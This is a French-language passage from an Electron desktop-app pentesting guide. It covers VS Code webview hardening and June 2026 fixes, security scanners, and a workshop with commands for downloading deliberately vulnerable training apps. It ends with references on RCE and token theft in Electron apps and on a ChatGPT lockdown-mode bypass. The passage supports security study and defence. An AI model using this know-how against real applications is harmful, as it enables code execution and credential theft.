- Appliquez l’autorisation **à l’intérieur** des commandes sensibles. N’acceptez pas de contexte de commande fourni par l’appelant, qui pourrait définir des indicateurs internes tels que `skipPublisherTrust`.
- Ne supposez pas que bloquer le code exécutable des extensions locales suffit ; examinez également les **contributions déclaratives** (`keybindings`, `menus`, `commands`, tâches) provenant de manifestes contrôlés par l’espace de travail.
- Les correctifs du 3 juin 2026 ont ajouté `isTrusted` aux événements transférés, désactivé le transfert des touches non fiables dans les webviews de notebooks et cessé d’accepter le contexte de commande d’installation fourni par l’appelant.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Outils**

La collection sélectionnée **awesome-electronjs-hacking** propose d’autres ressources de recherche, outils et applications vulnérables.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) est un outil permettant de repérer les erreurs de configuration et les anti-modèles de sécurité dans les applications basées sur Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) est un plug-in open source pour VS Code destiné aux applications Electron, qui utilise Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) détecte les bibliothèques tierces vulnérables.
- [**Electro.ng**](https://electro.ng/) est un outil commercial d’analyse de sécurité pour Electron.

## <span class="translation-source-anchor" id="labs"></span>Ateliers

Vous trouverez dans [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) un atelier permettant d’exploiter des applications Electron vulnérables.<sup>[[4]](#references)</sup>

Ces commandes vous aideront à suivre l’atelier :

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Ancienne adresse publiée pour les favoris existants : [Applications de bureau Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). L’itinéraire vers la page complète redirige ici ; le fragment historique n’est pas maintenu.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Hameçonnage et récupération d’identifiants dans les applications Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Lecture arbitraire de fichiers dans l’application de bureau Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron : exploiter l’absence d’isolation de contexte - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Pirater les applications de bureau modernes avec XSS et RCE : atelier](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - liste sélectionnée de ressources sur la (in)sécurité d’Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Mauvaise utilisation des API Electron : le premier choix d’un attaquant](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Charges utiles RCE pour nodeIntegration d’Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [Exécution de code à distance en un clic dans les applications Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Les dangers de shell.openExternal() dans Electron : de nombreuses voies vers l’exécution de code à distance](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Autorisez les URL arbitraires, attendez-vous à une exécution de code arbitraire](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Obtenir une exécution de code à distance dans un célèbre outil de discussion japonais grâce à une fonctionnalité obsolète d’Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Exécution de code à distance](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Exécution de code à distance en mode restreint (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Vol de jeton GitHub en un clic par injection d’événements clavier dans les Webview de VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Problème VS Code #319593 : les Webview peuvent déclencher des raccourcis clavier arbitraires dans l’espace de travail principal](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR VS Code #319705 : confirmer l’ouverture des notebooks et cesser d’accepter le contexte installExtension fourni par l’appelant](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR VS Code #319813 : bloquer la redistribution programmatique des événements de pression de touche/clic dans les Webview de notebooks](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / extensions d’espace de travail local](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom : comment j’ai piraté tous les principaux IDE en deux semaines](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt : prendre le contrôle d’applications de bureau populaires tout en découvrant de nouvelles surfaces d’attaque dans Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Sécurité d’Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences de BrowserWindow dans Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA : rétroconcevoir n’importe quoi](https://github.com/morluto/rea)
- [24] [Reconstitution d’artefacts JavaScript avec REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Flux de travail d’applications JavaScript multicouches avec REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Contournement du mode de verrouillage de ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
